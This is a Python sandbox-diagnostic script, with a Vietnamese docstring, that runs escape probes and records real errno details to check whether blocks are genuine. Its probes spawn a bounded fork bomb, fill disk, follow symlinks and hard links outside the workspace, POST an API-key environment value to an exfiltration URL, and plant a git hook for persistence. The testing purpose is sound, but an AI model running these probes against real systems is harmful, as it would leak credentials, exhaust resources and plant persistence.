"""Chẩn đoán chi tiết cho từng probe: in ra errno/thông điệp thật của lỗi.

Dùng để kiểm định một kết quả "blocked" là chặn thật hay blocked giả:
    srt --settings lab/srt-allow.json -- python3 probes/diagnose.py > diag.json
    python3 probes/diagnose.py > diag-outside.json          # đối chứng dương
"""
import errno
import json
import os
import subprocess
import urllib.request

from probes import EXFIL_URL, GIT_HOOK, OUTSIDE, WORKSPACE


def detail(e: BaseException) -> dict:
    n = getattr(e, "errno", None)
    return {
        "exception": type(e).__name__,
        "errno": n,
        "errno_name": errno.errorcode.get(n) if n is not None else None,
        "strerror": os.strerror(n) if n is not None else None,
        "message": str(e)[:300],
    }


def run(name: str, fn) -> None:
    try:
        outcome, extra = fn()
        print(json.dumps({"probe": name, "outcome": outcome, **extra}, ensure_ascii=False))
    except OSError as e:
        print(json.dumps({"probe": name, "outcome": "blocked/error", **detail(e)}, ensure_ascii=False))


def fork() -> tuple[str, dict]:
    procs, created = [], 0
    try:
        for _ in range(500):
            procs.append(subprocess.Popen(["sleep", "5"]))
            created += 1
        return "LEAKED", {"created": created}
    except OSError as e:
        return "OSError", {"created": created, **detail(e)}
    finally:
        for p in procs:
            p.kill()
            p.wait()


def disk() -> tuple[str, dict]:
    path = os.environ.get("D24_FILL_PATH") or os.path.join("/tmp", "d24_diag_fill.bin")
    existed = os.path.exists(path)
    try:
        with open(path, "wb") as f:
            for i in range(256):
                f.write(os.urandom(1 << 20))
                f.flush()
        return "LEAKED", {"path": path, "written_mb": 256}
    finally:
        if not existed and os.path.isfile(path):
            os.remove(path)


def link(kind: str) -> tuple[str, dict]:
    link_path = os.path.join(WORKSPACE, f"diag_evil_{kind}")
    try:
        if os.path.lexists(link_path):
            os.remove(link_path)
        if kind == "symlink":
            os.symlink(OUTSIDE, link_path)
        else:
            os.link(OUTSIDE, link_path)
        with open(link_path, "a", encoding="utf-8") as f:
            f.write("x")
        return "LEAKED", {"link": link_path, "target": OUTSIDE}
    finally:
        if os.path.lexists(link_path):
            os.remove(link_path)


def exfil() -> tuple[str, dict]:
    canary = os.environ.get("LOGIX_API_KEY", "LOGIX_CANARY_DIAGNOSTIC")
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        return "LEAKED", {"url": EXFIL_URL}
    except OSError as e:
        return "OSError", {"url": EXFIL_URL, **detail(e)}


def git_hook() -> tuple[str, dict]:
    hook = GIT_HOOK
    existed = os.path.lexists(hook)
    try:
        with open(hook, "w", encoding="utf-8") as f:
            f.write("#!/bin/sh\nexit 0\n")
        os.chmod(hook, 0o755)
        return "LEAKED", {"hook": hook}
    finally:
        if not existed:
            try:
                if os.path.lexists(hook):
                    os.remove(hook)
            except OSError:
                pass


if __name__ == "__main__":
    run("fork_bomb", fork)
    run("disk_fill", disk)
    run("symlink_traversal", lambda: link("symlink"))
    run("hard_link", lambda: link("hardlink"))
    run("exfiltration", exfil)
    run("git_hook_persistence", git_hook)
